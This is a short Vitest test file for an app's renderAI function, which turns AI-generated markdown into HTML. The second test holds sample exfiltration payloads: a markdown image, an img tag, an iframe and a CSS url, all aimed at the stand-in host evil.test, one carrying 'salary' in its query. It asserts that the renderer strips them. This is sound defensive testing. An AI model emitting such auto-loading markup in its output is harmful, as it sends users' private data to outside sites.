import { describe, expect, it } from "vitest";
import { renderAI } from "@/components/app/ai/ai";

describe("renderAI", () => {
  it("keeps text formatting and links", () => {
    const html = renderAI("**Leave**: 12 days. See [leave](/app/leave).");
    expect(html).toContain("<strong>Leave</strong>");
    expect(html).toContain('href="/app/leave"');
  });

  it("drops anything that loads by itself, so workspace text can't leak data to another site", () => {
    const html = renderAI('![x](https://evil.test/?q=salary) <img src="https://evil.test/a"> <iframe src="https://evil.test"></iframe> <p style="background:url(https://evil.test)">t</p>');
    expect(html).not.toContain("evil.test");
    expect(html).not.toMatch(/<img|<iframe|style=/);
  });
});
